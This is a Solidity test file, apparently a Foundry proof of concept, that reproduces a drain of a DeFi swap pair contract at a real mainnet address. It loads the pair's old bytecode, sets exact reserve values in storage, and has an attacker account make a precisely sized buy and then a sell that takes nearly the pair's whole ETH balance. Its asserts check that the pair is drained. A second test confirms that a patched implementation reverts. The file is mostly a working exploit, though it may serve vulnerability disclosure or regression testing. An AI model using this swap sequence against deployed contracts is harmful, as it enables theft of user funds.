// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface Vm {
    function readFile(string calldata) external view returns (string memory);
    function parseBytes(string calldata) external pure returns (bytes memory);
    function etch(address target, bytes calldata newRuntimeBytecode) external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function deal(address who, uint256 newBalance) external;
    function prank(address newSender) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
}
contract BabyBoomSnapshotTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PAIR_0EE6 = 0x0EE6088C003c73cC072888AcdB9892b84A28664B;
    address constant TOKEN_5 = 0xe821e0367e02B09F146EF18D9F54F073ef409B75;
    bytes32 constant OLD_HASH = 0x01309522b98033260eec4d8ab6339e8e93afc969fd8ed52a77009100c4fc8b94;
    address constant ATTACKER = address(0x00000000000000000000000000000000000A11cE);

    event log_named_uint(string key, uint256 val);

    function _loadOld() internal returns (bytes memory code) {
        code = vm.parseBytes(vm.readFile("test/pair_old.hex"));
        require(keccak256(code) == OLD_HASH, "old runtime hash");
        vm.etch(PAIR_0EE6, code);
    }
    function _setPair(uint256 B, uint256 R1) internal {
        vm.store(PAIR_0EE6, bytes32(uint256(0)), bytes32(uint256(1)));
        vm.store(PAIR_0EE6, bytes32(uint256(1)), bytes32(uint256(1)));
        vm.store(PAIR_0EE6, bytes32(uint256(0x33)), bytes32(uint256(uint160(0x0dB9ea3c097fC9fD709da54aA1eFcd6FFb3DdE2C))));
        vm.store(PAIR_0EE6, bytes32(uint256(0x34)), bytes32(uint256(uint160(TOKEN_5))));
        vm.store(PAIR_0EE6, bytes32(uint256(0x35)), bytes32(uint256(50e18)));
        vm.store(PAIR_0EE6, bytes32(uint256(0x36)), bytes32(uint256(146.52e18)));
        vm.store(PAIR_0EE6, bytes32(uint256(0x37)), bytes32(uint256(50e18 + B)));
        vm.store(PAIR_0EE6, bytes32(uint256(0x38)), bytes32(R1));
        vm.deal(PAIR_0EE6, B);
    }
    function _swap(bool isBuy, uint256 amountIn, uint256 value) internal returns (uint256) {
        bytes memory data = abi.encodeWithSignature("swap(bool,uint256,uint256,uint256)", isBuy, amountIn, 0, type(uint256).max);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = PAIR_0EE6.call{value: value}(data);
        require(ok, "swap failed");
        return ret.length >= 32 ? abi.decode(ret, (uint256)) : 0;
    }
    function test_live_exact_state_drain_logged() public {
        _loadOld();
        bytes memory tokCode = vm.parseBytes(vm.readFile("test/token.hex"));
        vm.etch(TOKEN_5, tokCode);
        uint256 B = 328601900185222503;
        uint256 R1 = 10659559125593212923372053;
        uint256 TS = 10730001910000000000000000;
        _setPair(B, R1);
        vm.store(TOKEN_5, bytes32(uint256(2)), bytes32(TS));
        vm.store(TOKEN_5, keccak256(abi.encode(PAIR_0EE6, uint256(0))), bytes32(R1));
        uint256 x = 2794616079539513687;
        vm.deal(ATTACKER, 10e18);
        uint256 startBal = ATTACKER.balance;
        _swap(true, x, x);
        uint256 got = IERC20(TOKEN_5).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IERC20(TOKEN_5).approve(PAIR_0EE6, type(uint256).max);
        _swap(false, got, 0);
        uint256 profit = ATTACKER.balance - startBal;
        emit log_named_uint("pair_initial_balance", B);
        emit log_named_uint("capital_x", x);
        emit log_named_uint("tokens_bought", got);
        emit log_named_uint("profit_wei", profit);
        emit log_named_uint("pair_after_balance", PAIR_0EE6.balance);
        require(profit >= B - 1, "profit below pair balance");
        require(PAIR_0EE6.balance <= 1, "pair not drained");
    }
    function test_negative_new_impl_swap_reverts() public {
        bytes memory code = vm.parseBytes(vm.readFile("test/pair_new.hex"));
        require(keccak256(code) == 0x33a24cd2cde8455f04dd3fadf9e7a59fafc9277197172dfeae9a88ed023d9afd, "new hash");
        address np = address(0x97eE6Ea3cE76e6064021e06B9b6363a2042C0f8E);
        vm.etch(np, code);
        vm.store(np, bytes32(uint256(0x33)), bytes32(uint256(uint160(0x0dB9ea3c097fC9fD709da54aA1eFcd6FFb3DdE2C))));
        vm.store(np, bytes32(uint256(0x34)), bytes32(uint256(uint160(TOKEN_5))));
        vm.store(np, bytes32(uint256(0x35)), bytes32(uint256(50e18)));
        vm.store(np, bytes32(uint256(0x38)), bytes32(uint256(1e24)));
        vm.deal(np, 0.5e18);
        vm.prank(ATTACKER);
        (bool ok,) = np.call(abi.encodeWithSignature("swap(bool,uint256,uint256,uint256)", true, 1e17, 0, type(uint256).max));
        require(!ok, "new impl swap should revert");
    }
}
